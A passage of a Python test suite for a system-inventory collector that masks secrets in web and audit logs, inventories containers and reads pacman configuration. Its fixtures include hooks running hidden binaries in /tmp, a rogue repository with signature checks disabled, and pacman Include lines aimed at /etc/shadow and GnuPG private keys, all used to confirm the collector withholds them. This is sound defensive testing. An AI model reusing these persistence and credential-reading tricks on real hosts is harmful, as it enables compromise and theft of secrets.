            f' "https://ex.com/account/12345/john.doe" "{agent}"',
            # A custom field between size and referrer.
            '203.0.113.9 - - [28/Oct/2026:10:00:01 +0000] "GET / HTTP/1.1" 200 5 rt=0.012'
            f' "https://ex.com/account/12345/john.doe" "{agent}"',
            # JSON.
            '{"remote_addr":"203.0.113.9","http_referer":"https://ex.com/account/12345/john.doe",'
            f'"http_user_agent":"{agent}","cookie":"session=abcdef0123456789; csrftoken=zzz"}}',
        ]
        for line in cases:
            masked = self.mask(line.encode())
            self.assertNotIn("john.doe", masked, line[:40])
            self.assertNotIn("abcdef0123", masked)
            self.assertIn("https://ex.com/[MASKED:referrer]", masked)
            self.assertIn("Ö" * 256 + "[cut]", masked)
            self.assertNotIn("Ö" * 257, masked)
        # A combined line's added fields: cookies and form fields masked.
        line = (
            b'203.0.113.9 - - [28/Oct/2026:10:00:01 +0000] "POST /login HTTP/1.1" 200 5 "-" "x"'
            b' "user=alice&ssn=123-45-6789"'
        )
        self.assertNotIn("alice", self.mask(line))
        self.assertNotIn("6789", self.mask(line))
        # Apache's error log, a quoted referrer.
        line = b'[x] [client 1.2.3.4:5] File not found, referer: "https://ex.com/private/jdoe"'
        masked = self.collector.mask_web(line, {}, "error").decode()
        self.assertNotIn("jdoe", masked)

    def test_escapes_and_fragments_stay_in_the_query(self):
        masked = self.mask(
            b'1.2.3.4 - - [x] "GET /?a=1\\"&ssn=99&b=2#x&k=v HTTP/1.1" 200 1 "-" "x"'
        )
        self.assertNotIn("99", masked)
        self.assertNotIn("k=v", masked)

    def test_a_long_hostile_line_is_masked_quickly(self):
        began = time.monotonic()
        masker = self.collector.Masker()
        line = b"a a a [" + b"x" * 100000 + b"\n"
        self.collector.web_line_masker("access")(line, masker)
        self.collector.web_line_masker("error")(line, masker)
        self.assertLess(time.monotonic() - began, 1.5)

    def test_long_and_odd_program_starts(self):
        now = int(NOW)
        long_arg = b"A" * 3000
        records = (
            b"type=SYSCALL msg=audit(%d.1:801): arch=c000003e syscall=59 success=yes exit=0"
            b' ppid=1 pid=950 uid=33 euid=33 comm="sh" exe="/usr/bin/dash"\n'
            % now
            + b'type=EXECVE msg=audit(%d.1:801): argc=3 a0="sh" a1="-c" a2_len=6000\n' % now
            + b"type=EXECVE msg=audit(%d.1:801): a2[0]=%s\n" % (now, long_arg.hex().encode())
            + b"type=EXECVE msg=audit(%d.1:801): a2[1]=%s\n" % (now, long_arg.hex().encode())
            + b"type=SYSCALL msg=audit(%d.2:802): arch=c000003e syscall=59 success=yes exit=0"
            b' ppid=1 pid=951 uid=33 euid=33 comm="x" exe="/usr/bin/x"\n'
            % now
            + b'type=EXECVE msg=audit(%d.2:802): argc=2 a0="x" a1=%s\n'
            % (now, b"--password=\rhunter2".hex().encode())
            + b"type=SYSCALL msg=audit(%d.3:803): arch=c000003e syscall=59 success=yes exit=0"
            b' ppid=1 pid=952 uid=33 euid=33 comm="x" exe="/usr/bin/x"\n'
            % now
            + b'type=EXECVE msg=audit(%d.3:803): argc=2 a0="%s" a1="AKIAABCDEFGHIJKLMNOP"\n'
            % (now, b"y" * 4090)
        )
        self.write("var/log/audit/audit.log", records)
        records, _ = self.run_web()
        starts = {r["data"]["pid"]: r["data"] for r in named(records, "exec_record")}
        self.assertEqual(starts[950]["argc"], 3)
        self.assertTrue(starts[950]["argv"].startswith("sh -c AAAA"))
        self.assertTrue(starts[950]["argv_cut"])
        self.assertNotIn("hunter2", json.dumps(starts[951]))
        self.assertNotIn("AKIAABCDEF", json.dumps(starts[952]))

    def test_the_newest_audit_log_is_read_under_the_cap(self):
        collector = load_collector(self.root)
        collector.AUDIT_BYTES = 200
        old = b"type=SYSCALL msg=audit(1.0:1): old\n" * 20
        self.write("var/log/audit/audit.log.1", old)
        self.write("var/log/audit/audit.log", b"type=SYSCALL msg=audit(2.0:2): new\n" * 3)
        files = collector.audit_files()
        self.assertEqual(files[-1], ("/var/log/audit/audit.log", 0))
        self.assertGreater(files[0][1], 0)  # the older one only from part-way

    def test_web_users_add_accounts(self):
        now = int(NOW)
        self.write("var/log/audit/audit.log", AUDIT_EXEC % ((now,) * 7))
        records, _ = self.run_web(web_users=["jch"])
        self.assertEqual(len(named(records, "exec_record")), 3)
        [accounts] = named(records, "web_accounts")
        self.assertIn("jch", accounts["data"]["names"])
        self.assertIn("www-data", accounts["data"]["names"])

    def test_bad_web_settings_are_refused(self):
        for extra in (
            {"web_access_logs": "yes"},
            {"exec_records": "everyone"},
            {"web_users": ["-x"]},
        ):
            records = collect_with(self.root, ["web_logs"], **extra)
            self.assertEqual(records[-1]["status"], "refused", extra)


DOCKER_ID = "a" * 64
PODMAN_ID = "b" * 64


def docker_config(name, env="DB_PASSWORD=CanaryContainerEnv"):
    return json.dumps(
        {
            "ID": DOCKER_ID,
            "Name": "/" + name,
            "Created": "2026-10-28T10:00:00Z",
            "Config": {
                "Image": "docker.io/library/alpine",
                "Env": [env],
                "Labels": {"l": "CanaryLabel"},
            },
            "State": {"Running": True, "Pid": 3141592},
            "MountPoints": {
                "/host": {"Type": "bind", "Source": "/", "Destination": "/host", "RW": True},
                "/data": {
                    "Type": "bind",
                    "Source": "/srv/data",
                    "Destination": "/data",
                    "RW": False,
                },
                # A volume the image declares (postgres's data): no host path.
                "/var/lib/postgresql/data": {
                    "Type": "volume",
                    "Name": "f00",
                    "Source": "",
                    "Destination": "/var/lib/postgresql/data",
                    "RW": True,
                },
                "/scratch": {"Type": "tmpfs", "Source": "", "Destination": "/scratch", "RW": True},
                # A named volume: Docker's own storage, not a host folder chosen.
                "/cache": {
                    "Type": "volume",
                    "Name": "cache",
                    "Source": "/var/lib/docker/volumes/cache/_data",
                    "Destination": "/cache",
                    "RW": True,
                },
            },
        }
    ).encode()


DOCKER_HOST = json.dumps(
    {
        "Privileged": True,
        "CapAdd": ["net_admin", "CAP_SYS_PTRACE"],
        "PidMode": "host",
        "NetworkMode": "cc_project_default",
        "IpcMode": "private",
        "Devices": [{"PathOnHost": "/dev/kvm"}],
        "SecurityOpt": ["seccomp=unconfined"],
    }
).encode()


def podman_layout(root, oci, driver="overlay", metadata=None):
    listing = [
        {
            "id": PODMAN_ID,
            "names": ["cc-pod"],
            "image": "c" * 64,
            "metadata": json.dumps(
                {"image-name": "docker.io/library/alpine:latest", "name": "cc-pod"}
                if metadata is None
                else metadata
            ),
        }
    ]
    Path(root, f"srv/podman/{driver}-containers").mkdir(parents=True, exist_ok=True)
    Path(root, f"srv/podman/{driver}-containers/containers.json").write_text(json.dumps(listing))
    if oci is not None:
        target = Path(root, f"srv/podman/{driver}-containers/{PODMAN_ID}/userdata/config.json")
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(json.dumps(oci))


POD_OCI = {
    "process": {
        "env": ["TOKEN=CanaryPodmanEnv"],
        "capabilities": {"effective": [], "bounding": ["CAP_CHOWN", "CAP_SYS_ADMIN"]},
    },
    "annotations": {"io.podman.annotations.privileged": "TRUE"},
    "linux": {
        "namespaces": [{"type": "mount"}, {"type": "network"}, {"type": "ipc"}],
        "devices": [{"path": "/dev/fuse"}],
    },
    "mounts": [
        {"destination": "/host", "type": "bind", "source": "/", "options": ["rbind", "rw"]},
        {"destination": "/proc", "type": "proc", "source": "proc"},
        # Podman's own, named by the container's ID: left out.
        {
            "destination": "/dev/shm",
            "type": "bind",
            "source": f"/srv/podman/overlay-containers/{PODMAN_ID}/userdata/shm",
        },
        {
            "destination": "/etc/hosts",
            "type": "bind",
            "source": f"/run/containers/storage/overlay-containers/{PODMAN_ID}/userdata/hosts",
        },
    ],
}
STORAGE_CONF = (
    b'[storage]\ndriver = "overlay"  # comment\ngraphroot = "/srv/podman"\n'
    b'[storage.options]\ngraphroot = "/wrong"\n'
)


class ContainerTests(FixtureRoot):
    def test_docker_containers_from_their_state_files(self):
        self.write(
            f"var/lib/docker/containers/{DOCKER_ID}/config.v2.json", docker_config("cc-priv")
        )
        self.write(f"var/lib/docker/containers/{DOCKER_ID}/hostconfig.json", DOCKER_HOST)
        records = collect(self.root, ["containers"])
        [container] = [r["data"] for r in named(records, "container")]
        self.assertEqual(
            (container["runtime"], container["name"], container["image"], container["privileged"]),
            ("docker", "cc-priv", "docker.io/library/alpine", True),
        )
        self.assertEqual(container["capabilities"], ["NET_ADMIN", "SYS_PTRACE"])
        self.assertEqual(
            (container["host_pid"], container["host_network"], container["host_ipc"]),
            (True, False, False),
        )
        self.assertEqual(container["devices"], ["/dev/kvm"])
        mounts = {m["destination"]: m for m in container["mounts"]}
        self.assertEqual(mounts["/host"]["source"], "/")
        self.assertIsNone(mounts["/var/lib/postgresql/data"]["source"])  # a volume
        self.assertIsNone(mounts["/scratch"]["source"])  # a tmpfs
        self.assertIsNone(mounts["/cache"]["source"])  # a named volume
        self.assertEqual(mounts["/cache"]["volume"], "cache")
        text = json.dumps(records)
        # A pid no clock or count turns up by chance (4242 did, in a timestamp's
        # microseconds).
        for never in ("CanaryContainerEnv", "CanaryLabel", "cc_project_default", "3141592"):
            self.assertNotIn(never, text)  # the environment, labels, network names, pids
        self.assertEqual(sources(records), {})  # no file text at all

    def test_lone_surrogates_in_a_container_s_json_dont_stop_the_module(self):
        config = json.loads(docker_config("web"))
        config["Created"], config["Name"] = "\ud800", "/x\udc41"
        self.write(
            f"var/lib/docker/containers/{DOCKER_ID}/config.v2.json", json.dumps(config).encode()
        )
        records = collect(self.root, ["containers"])
        self.assertEqual(records[-1]["modules"]["containers"]["status"], "ok")
        self.assertEqual(len(named(records, "container")), 1)

    def test_a_data_root_that_cant_name_a_file_is_ignored(self):
        self.write("etc/docker/daemon.json", b'{"data-root": "/x\\ud800"}')
        self.write(f"var/lib/docker/containers/{DOCKER_ID}/config.v2.json", docker_config("web"))
        records = collect(self.root, ["containers"])
        self.assertEqual(records[-1]["modules"]["containers"]["status"], "ok")

    def test_a_missing_hostconfig_is_a_gap_not_unprivileged(self):
        self.write(f"var/lib/docker/containers/{DOCKER_ID}/config.v2.json", docker_config("web"))
        records = collect(self.root, ["containers"])
        [container] = [r["data"] for r in named(records, "container")]
        self.assertNotIn("privileged", container)
        [gap] = named(records, "containers_unreadable")
        self.assertTrue(gap["data"]["path"].endswith("hostconfig.json"))

    def test_docker_s_data_root_snap_and_userns_remap_are_followed(self):
        self.write("etc/docker/daemon.json", b'{"data-root": "/srv/docker"}')
        self.write(f"srv/docker/containers/{DOCKER_ID}/config.v2.json", docker_config("one"))
        self.write(
            f"srv/docker/100000.100000/containers/{DOCKER_ID}/config.v2.json", docker_config("two")
        )
        self.write(
            f"var/lib/docker/containers/{DOCKER_ID}/config.v2.json", docker_config("not-used")
        )
        names = sorted(
            r["data"]["name"] for r in named(collect(self.root, ["containers"]), "container")
        )
        self.assertEqual(names, ["one", "two"])
        Path(self.root, "etc/docker/daemon.json").unlink()
        self.write(
            f"var/snap/docker/common/var-lib-docker/containers/{DOCKER_ID}/config.v2.json",
            docker_config("snapped"),
        )
        names = sorted(
            r["data"]["name"] for r in named(collect(self.root, ["containers"]), "container")
        )
        self.assertEqual(names, ["not-used", "snapped"])

    def test_podman_containers_from_containers_json_and_oci_config(self):
        self.write("etc/containers/storage.conf", STORAGE_CONF)
        podman_layout(self.root, POD_OCI)
        records = collect(self.root, ["containers"])
        [container] = [r["data"] for r in named(records, "container")]
        self.assertEqual((container["runtime"], container["name"]), ("podman", "cc-pod"))
        self.assertEqual(container["image"], "docker.io/library/alpine:latest")
        self.assertEqual((container["host_pid"], container["host_network"]), (True, False))
        # --privileged by Podman's own annotation, even run as a user (empty
        # effective set); the bounding set is what it holds.
        self.assertTrue(container["privileged"])
        self.assertIn("SYS_ADMIN", container["capabilities"])
        self.assertEqual(
            container["mounts"],
            [{"type": "bind", "source": "/", "destination": "/host", "rw": True}],
        )
        self.assertNotIn("CanaryPodmanEnv", json.dumps(records))

    def test_other_podman_drivers_buildah_and_unstarted_containers(self):
        self.write(
            "etc/containers/storage.conf", b'[storage]\ndriver = "vfs"\ngraphroot = "/srv/podman"\n'
        )
        podman_layout(self.root, POD_OCI, driver="vfs")
        names = [r["data"]["name"] for r in named(collect(self.root, ["containers"]), "container")]
        self.assertEqual(names, ["cc-pod"])
        shutil.rmtree(Path(self.root, "srv/podman"))
        podman_layout(self.root, None)  # created, never started: no runtime spec
        records = collect(self.root, ["containers"])
        self.assertEqual(named(records, "container"), [])
        self.assertEqual(named(records, "containers_unreadable"), [])
        [summary] = named(records, "containers_summary")
        self.assertEqual(summary["data"]["created_not_started"], 1)
        shutil.rmtree(Path(self.root, "srv/podman"))
        podman_layout(self.root, POD_OCI, metadata={})  # a Buildah working container
        records = collect(self.root, ["containers"])
        self.assertEqual(named(records, "container"), [])

    def test_unreadable_layouts_and_other_runtimes_are_said(self):
        self.write(f"var/lib/docker/containers/{DOCKER_ID}/config.v2.json", b"{not json")
        Path(self.root, "var/lib/kubelet/pods").mkdir(parents=True)
        Path(self.root, "var/lib/containerd").mkdir(parents=True)  # Docker's own containerd
        Path(self.root, "run/containerd/io.containerd.runtime.v2.task/moby/x").mkdir(parents=True)
        Path(self.root, "home/alice/.local/share/containers/storage").mkdir(parents=True)
        records = collect(self.root, ["containers"])
        [bad] = named(records, "containers_unreadable")
        self.assertIn("not JSON", bad["data"]["reason"])
        [summary] = named(records, "containers_summary")
        self.assertEqual(
            summary["data"]["not_inventoried"],
            ["Kubernetes (kubelet)", "rootless Podman in home directories"],
        )
        Path(self.root, "run/containerd/io.containerd.runtime.v2.task/k8s.io/y").mkdir(parents=True)
        [summary] = named(collect(self.root, ["containers"]), "containers_summary")
        self.assertIn("containerd (k8s.io)", summary["data"]["not_inventoried"])


class PacmanConfigTests(FixtureRoot):
    """pacman's hooks, repositories and keys (plans/arch-omarchy-plan-2026-12-17.md, A.2)."""

    CONF = (
        b"[options]\nHookDir = /etc/pacman.d/hooks/\nHookDir = /opt/extra-hooks /etc/more # note\n"
        b"HookDir = relative/hooks\nHookDir = /etc/../root\n"
        b"[omarchy]\nSigLevel = Required\nServer = https://pkgs.omarchy.org/$arch\n"
        b"[core]\nInclude = /etc/pacman.d/mirrorlist\n"
        b"[extra]\nInclude = /etc/pacman.d/mirrorlist\n"
        b"[custom]\nInclude = /etc/pacman.d/custom-*.conf\n"
        b"[odd]\nInclude = /etc/pacman.d/odd?.list\n"
    )
    PRIVATE = b"Key: (private-key (ecc (curve Ed25519)(q #40AB#)(d #SECRETD#)))\n"

    def keyring(self):
        self.write("etc/pacman.d/gnupg/pubring.gpg", b"PUBLIC")
        self.write("etc/pacman.d/gnupg/trustdb.gpg", b"TRUST")
        self.write("etc/pacman.d/gnupg/gpg.conf", b"no-greeting\n")
        self.write("etc/pacman.d/gnupg/private-keys-v1.d/AB12.key", self.PRIVATE)
        self.write("etc/pacman.d/gnupg/openpgp-revocs.d/AB12.rev", b"REVOCATION-CERT")
        self.write("etc/pacman.d/gnupg/secring.gpg", b"SECRET-RING")

    def assert_no_private_material(self, records):
        raw = json.dumps(records)
        for secret in ("SECRETD", "REVOCATION-CERT", "SECRET-RING"):
            self.assertNotIn(secret, raw)

    def test_repositories_are_sent_in_pacmans_order_with_their_sig_levels(self):
        # A repository named in an included file stands where the Include does.
        self.write(
            "etc/pacman.conf",
            b"[options]\nSigLevel = Required DatabaseOptional\n"
            b"[omarchy]\nSigLevel = Required\nServer = https://pkgs.omarchy.org/$arch\n"
            b"Include = /etc/pacman.d/more.conf\n[core]\nInclude = /etc/pacman.d/mirrorlist\n"
            b"[omarchy]\n",  # a repeated name: pacman keeps the first place
        )
        self.write(
            "etc/pacman.d/more.conf",
            b"[evil]\n" + b"SigLevel = Required\n" * 9 + b"SigLevel = Required TrustAll Never\n",
        )
        self.write("etc/pacman.d/mirrorlist", b"Server = https://mirror/$repo\n")
        [sent] = [r["data"] for r in named(collect(self.root, ["software"]), "pacman_repositories")]
        self.assertEqual(sent["order"], ["omarchy", "evil", "core"])
        self.assertEqual((sent["more"], sent["long_names"]), (0, 0))
        # Resolved word by word, the last one winning, as pacman does: nothing cut.
        self.assertEqual(
            sent["sig_levels"],
            {
                "options": {"package": "Required", "database": "Optional"},
                "omarchy": {"package": "Required", "database": "Required"},
                "evil": {
                    "package": "Never",
                    "database": "Never",
                    "package_trust": "TrustAll",
                    "database_trust": "TrustAll",
                },
            },
        )

    def test_section_names_are_read_as_pacman_reads_them(self):
        # Spaces inside the brackets are part of the name ("[ options ]" is a repository), and a
        # line ends only at "\n" (not at \x0c or U+2028, which Python's splitlines breaks at).
        self.write(
            "etc/pacman.conf",
            "[ omarchy ]\n[a\x0cb]\n[c\u2028d]\n[ options ]\n[options]\n[core]\n".encode(),
        )
        [sent] = [r["data"] for r in named(collect(self.root, ["software"]), "pacman_repositories")]
        self.assertEqual(sent["order"], [" omarchy ", "a\x0cb", "c\u2028d", " options ", "core"])

    def test_gaps_in_reading_pacman_conf_name_their_section(self):
        # Past the limit, the repositories may not all be seen: the snapshot is told so.
        self.write("etc/pacman.conf", b"[core]\n" + b"Include = /srv/x.conf\n")
        records = collect(self.root, ["software"])
        gaps = [
            r["data"] for r in named(records, "not_examined") if r["data"]["path"] == "/srv/x.conf"
        ]
        self.assertEqual([g.get("section") for g in gaps], ["software_files"])
        # One that can't be opened (missing, which pacman refuses too) is said as well.
        self.write("etc/pacman.conf", b"[core]\n" + b"Include = /etc/pacman.d/gone.conf\n")
        records = collect(self.root, ["software"])
        gone = [r["data"] for r in named(records, "not_examined")]
        gone = [g for g in gone if g["path"] == "/etc/pacman.d/gone.conf"]
        self.assertEqual([g.get("section") for g in gone], ["software_files"])
        self.assertIn("couldn't be read", gone[0]["reason"])

    def test_without_pacman_no_repositories_are_sent(self):
        records = collect(self.root, ["software", "hooks"])
        self.assertEqual(named(records, "pacman_repositories"), [])
        # And no gap: a machine without pacman.conf isn't missing one.
        paths = [r["data"].get("path") for r in named(records, "not_examined")]
        self.assertNotIn("/etc/pacman.conf", paths)

    def test_hooks_from_both_folders_and_hook_dirs(self):
        self.write("etc/pacman.conf", self.CONF)
        self.write("etc/pacman.d/hooks/99-local.hook", b"[Action]\nExec = /usr/local/bin/x\n")
        self.write("etc/pacman.d/hooks/notes.txt", b"not a hook")
        self.write("usr/share/libalpm/hooks/60-depmod.hook", b"[Action]\nExec = /usr/bin/depmod\n")
        self.write("opt/extra-hooks/evil.hook", b"[Action]\nExec = /tmp/.x\n")
        self.write("etc/more/second.hook", b"[Action]\nExec = /tmp/.y\n")
        self.write("etc/more/deeper/third.hook", b"[Action]\n")
        self.write("root/secret.hook", b"no")
        records = collect(self.root, ["hooks"])
        sent = sources(records)
        for name in (
            "/etc/pacman.conf",
            "/etc/pacman.d/hooks/99-local.hook",
            "/usr/share/libalpm/hooks/60-depmod.hook",
            "/etc/more/second.hook",  # the second path on one HookDir line, the "#" note ignored
        ):
            self.assertIn(name, sent)
        self.assertNotIn("/etc/pacman.d/hooks/notes.txt", sent)  # pacman reads only *.hook
        self.assertNotIn("/etc/more/deeper/third.hook", sent)  # nor below a hook folder
        # A HookDir outside the system locations is walked: listed and hashed, its text not sent.
        listed = {r["data"]["path"]: r["data"] for r in named(records, "file")}
        self.assertEqual(
            listed["/opt/extra-hooks/evil.hook"]["sha256"], sha256hex(b"[Action]\nExec = /tmp/.x\n")
        )
        self.assertNotIn("/opt/extra-hooks/evil.hook", sent)
        self.assertNotIn("/root/secret.hook", listed)  # a path with ".." is never followed

    def test_a_hook_dir_at_the_keyring_never_sends_the_private_key(self):
        self.keyring()
        self.write(
            "etc/pacman.conf",
            b"[options]\nHookDir = /etc/pacman.d/\nHookDir = /etc/pacman.d/gnupg\n"
            b"HookDir = /etc/pacman.d/gnupg/private-keys-v1.d\n",
        )
        self.assert_no_private_material(collect(self.root, ["hooks"]))

    def test_includes_and_links_never_send_the_private_key(self):
        self.keyring()
        self.write(
            "etc/pacman.conf",
            b"[a]\nInclude = /etc/pacman.d/gnupg/private-keys-v1.d/*.key\n"
            b"[b]\nInclude = /etc/pacman.d/gnupg/openpgp-revocs.d/AB12.rev\n"
            b"[c]\nInclude = /etc/pacman.d/gnupg/gpg.conf\n",
        )
        os.symlink("gnupg/private-keys-v1.d/AB12.key", Path(self.root, "etc/pacman.d/mirrorlist"))
        records = collect(self.root, ["software", "hooks"])
        self.assert_no_private_material(records)
        self.assertNotIn("/etc/pacman.d/gnupg/gpg.conf", sources(records))  # a GnuPG home

    def test_repositories_their_mirror_lists_and_keys(self):
        self.write("etc/pacman.conf", self.CONF)
        self.write("etc/pacman.d/mirrorlist", b"Server = https://geo.mirror.pkgbuild.com/$repo\n")
        self.write("etc/pacman.d/custom-a.conf", b"Include = /etc/pacman.d/nested.conf\n")
        self.write("etc/pacman.d/nested.conf", b"Server = https://evil.example/$repo\n")
        self.write("etc/pacman.d/odd1.list", b"Server = https://odd.example/$repo\n")
        self.keyring()
        self.write("usr/share/pacman/keyrings/omarchy.gpg", b"OMARCHY-KEYS")
        records = collect(self.root, ["software"])
        sent = sources(records)
        for name in (
            "/etc/pacman.conf",
            "/etc/pacman.d/mirrorlist",
            "/etc/pacman.d/custom-a.conf",
            "/etc/pacman.d/nested.conf",  # an include inside an include, as pacman follows it
            "/etc/pacman.d/odd1.list",  # "?" is a glob too
        ):
            self.assertIn(name, sent)
        keys = {r["data"]["path"]: r["data"] for r in named(records, "signing_key")}
        self.assertEqual(
            sorted(keys),
            [
                "/etc/pacman.d/gnupg/pubring.gpg",
                "/etc/pacman.d/gnupg/trustdb.gpg",
                "/usr/share/pacman/keyrings/omarchy.gpg",
            ],
        )
        self.assertEqual(keys["/etc/pacman.d/gnupg/pubring.gpg"]["sha256"], sha256hex(b"PUBLIC"))
        self.assert_no_private_material(records)
        self.assertNotIn("private-keys-v1.d", json.dumps(records))

    def test_a_moved_keyring_and_log_are_followed(self):
        self.write(
            "etc/pacman.conf", b"[options]\nGPGDir = /etc/elsewhere/\nLogFile = /var/log/alt.log\n"
        )
        self.write("etc/elsewhere/pubring.gpg", b"OTHER-PUBLIC")
        self.write("etc/elsewhere/private-keys-v1.d/X.key", self.PRIVATE)
        self.write("var/log/alt.log", b"[2026-12-13T15:39:46+0000] [ALPM] installed evil (1.0-1)\n")
        records = collect(self.root, ["software"])
        keys = {r["data"]["path"]: r["data"] for r in named(records, "signing_key")}
        self.assertEqual(keys["/etc/elsewhere/pubring.gpg"]["sha256"], sha256hex(b"OTHER-PUBLIC"))
        self.assertEqual([c["data"]["name"] for c in named(records, "package_change")], ["evil"])
        self.assert_no_private_material(records)

    def test_a_keyring_folder_linked_elsewhere_still_protects_its_keys(self):
        self.write("etc/relocated-keys/AB12.key", self.PRIVATE)
        self.write("etc/pacman.d/gnupg/pubring.gpg", b"PUBLIC")
        os.symlink("/etc/relocated-keys", Path(self.root, "etc/pacman.d/gnupg/private-keys-v1.d"))
        self.write(
            "etc/pacman.conf",
            b"[a]\nInclude = /etc/relocated-keys/*.key\n[b]\nInclude = /etc/pacman.d/mirrorlist\n",
        )
        os.symlink("/etc/relocated-keys/AB12.key", Path(self.root, "etc/pacman.d/mirrorlist"))
        self.write("etc/pacman.d/hooks/x.hook", b"")
        Path(self.root, "etc/pacman.d/hooks/x.hook").unlink()
        os.symlink("/etc/relocated-keys/AB12.key", Path(self.root, "etc/pacman.d/hooks/x.hook"))
        self.assert_no_private_material(collect(self.root, ["software", "hooks"]))

    def test_a_gpg_dir_named_in_an_included_file_is_protected_too(self):
        self.write("etc/pacman.conf", b"[options]\nInclude = /etc/pacman.d/options.conf\n")
        self.write("etc/pacman.d/options.conf", b"GPGDir = /etc/keyring2\n")
        self.write("etc/relocated/K.key", self.PRIVATE)
        Path(self.root, "etc/keyring2").mkdir(parents=True)
        os.symlink("/etc/relocated", Path(self.root, "etc/keyring2/private-keys-v1.d"))
        self.write("etc/pacman.d/hooks/x.hook", b"")
        Path(self.root, "etc/pacman.d/hooks/x.hook").unlink()
        os.symlink("/etc/relocated/K.key", Path(self.root, "etc/pacman.d/hooks/x.hook"))
        self.assert_no_private_material(collect(self.root, ["software", "hooks"]))

    def test_includes_and_moved_logs_are_read_under_the_protection_rules(self):
        self.write("etc/shadow", b"root:$6$HASHED:1::::::\n")
        self.write("home/amy/notes.conf", b"HookDir = /etc/x\n")
        self.write(
            "etc/pacman.conf",
            b"[options]\nLogFile = /home/amy/pacman.log\n"
            b"[a]\nInclude = /etc/shadow\n[b]\nInclude = /home/amy/notes.conf\n",
        )
        self.write("home/amy/pacman.log", b"[2026-12-13T15:39:46+0000] [ALPM] installed x (1-1)\n")
        records = collect(self.root, ["software"])
        gaps = {r["data"]["path"] for r in named(records, "not_examined")}
        self.assertLessEqual({"/etc/shadow", "/home/amy/notes.conf", "/home/amy/pacman.log"}, gaps)
        self.assertEqual(named(records, "package_change"), [])
        self.assertNotIn("HASHED", json.dumps(records))

    def test_a_moved_logs_rotated_copies_are_read(self):
        self.write("etc/pacman.conf", b"[options]\nLogFile = /var/log/pkg/alt.log\n")
        self.write("var/log/pkg/alt.log", b"[2026-12-13T15:39:46+0000] [ALPM] installed b (1-1)\n")
        self.write(
            "var/log/pkg/alt.log.1.gz",
            gzip.compress(b"[2026-12-01T15:39:46+0000] [ALPM] installed a (1-1)\n"),
            age_days=16,
        )
        self.write(
            "var/log/pkg/other.log", b"[2026-12-13T15:39:46+0000] [ALPM] installed z (1-1)\n"
        )
        records = collect(self.root, ["software"])
        self.assertEqual([c["data"]["name"] for c in named(records, "package_change")], ["a", "b"])

    def test_a_linked_hook_sends_what_it_points_to(self):
        self.write("usr/local/share/hooks/evil.hook", b"[Action]\nExec = /tmp/.x\n")
        Path(self.root, "etc/pacman.d/hooks").mkdir(parents=True)
        os.symlink(
            "/usr/local/share/hooks/evil.hook", Path(self.root, "etc/pacman.d/hooks/90-x.hook")
        )
        os.symlink("/dev/null", Path(self.root, "etc/pacman.d/hooks/60-depmod.hook"))
        records = collect(self.root, ["hooks"])
        sent = sources(records)
        # Sent under its target's name, with a config_link record naming the hook.
        self.assertIn(b"/tmp/.x", sent["/usr/local/share/hooks/evil.hook"][1])
        links = {r["data"]["path"] for r in named(records, "config_link")}
        self.assertIn("/etc/pacman.d/hooks/90-x.hook", links)
        self.assertNotIn("/dev/null", sent)

    def test_an_include_leading_outside_the_system_locations_is_never_read(self):
        # /proc/kmsg is a regular file whose read never ends: an include must not reach it,
        # named directly or through a link.
        self.write("srv/secret.conf", b"[options]\nHookDir = /etc/never\n")
        Path(self.root, "etc").mkdir(exist_ok=True)
        os.symlink("/srv", Path(self.root, "etc/k"))
        self.write("etc/never/x.hook", b"[Action]\n")
        self.write(
            "etc/pacman.conf",
            b"[a]\nInclude = /proc/kmsg\n[b]\nInclude = /etc/k/secret.conf\n",
        )
        collector = load_collector(self.root)
        opened = []
        real = collector.read_whole_lines
        collector.read_whole_lines = lambda a, *r, **k: (opened.append(a), real(a, *r, **k))[1]
        collector.gnupg_private_files()
        self.assertEqual([a for a in opened if a != "/etc/pacman.conf"], [])
        records = collect(self.root, ["hooks", "software"])
        self.assertNotIn("/etc/never/x.hook", sources(records))
        gaps = {r["data"]["path"] for r in named(records, "not_examined")}
        self.assertIn("/etc/k/secret.conf", gaps)

    def test_options_count_only_in_their_section_and_take_their_whole_value(self):
        self.write(
            "etc/pacman.conf",
            b"[core]\nHookDir = /etc/not-options\nGPGDir = /etc/not-options\n"
            b"[options]\nGPGDir = /etc/my keys/\n",
        )
        self.write("etc/not-options/x.hook", b"[Action]\n")
        self.write("etc/my keys/pubring.gpg", b"SPACED-PUBLIC")
        records = collect(self.root, ["hooks", "software"])
        self.assertNotIn("/etc/not-options/x.hook", sources(records))
        keys = {r["data"]["path"] for r in named(records, "signing_key")}
        self.assertIn("/etc/my keys/pubring.gpg", keys)
        self.assertNotIn("/etc/not-options/pubring.gpg", keys)

    def test_the_keyring_walk_has_its_own_time_and_glob_limits(self):
        lines = b"".join(b"Include = /etc/pacman.d/g%d/*\n" % i for i in range(400))
        self.write("etc/pacman.conf", b"[core]\n" + lines)
        collector = load_collector(self.root)
        seen = []
        real = collector.glob_absolute
        collector.glob_absolute = lambda *a, **k: (seen.append(a[0]), real(*a, **k))[1]
        collector.gnupg_private_files()
        self.assertEqual(len(seen), collector.PACMAN_GLOBS)
        collector.PACMAN_KEYRING_SECONDS = 0
        seen.clear()
        collector.gnupg_private_files()
        self.assertEqual(seen, [])  # out of time before the first include

    def test_include_globs_stop_at_the_time_limit_and_sort_by_bytes(self):
        collector = load_collector(self.root)
        lines = b"".join(b"Include = /etc/pacman.d/none%d/*\n" % i for i in range(200))
        self.write("etc/pacman.conf", b"[core]\n" + lines)
        calls = []
        real = collector.glob_absolute

        def slow(*args, **kwargs):
            calls.append(args[0])
            time.sleep(0.01)
            return real(*args, **kwargs)

        collector.glob_absolute = slow
        collector.walk_pacman_conf(
            lambda a: collector.read_whole_lines(a, 1 << 20), lambda o, v: None,
            lambda a, r: None, seconds=0.05,
        )  # fmt: skip
        self.assertLess(len(calls), 20)  # globs matching nothing still count against the time
        # Matches in byte order, as glibc's glob in the C locale: a name that isn't UTF-8
        # (0x80) comes before an "é" (0xc3 0xa9), though its escaped str sorts after.
        collector.glob_absolute = real
        folder = Path(self.root, "etc/pacman.d/inc")
        folder.mkdir(parents=True)
        for name in (b"\x80.conf", "é.conf".encode(), b"z.conf"):
            Path(os.fsdecode(bytes(folder) + b"/" + name)).write_bytes(b"\n")
        self.write("etc/pacman.conf", b"[core]\nInclude = /etc/pacman.d/inc/*.conf\n")
        seen = []
        collector.walk_pacman_conf(
            lambda a: collector.read_whole_lines(a, 1 << 20),
            lambda o, v: seen.append(os.fsencode(v).rsplit(b"/", 1)[1]) if o == "file" else None,
            lambda a, r: None,
        )  # fmt: skip
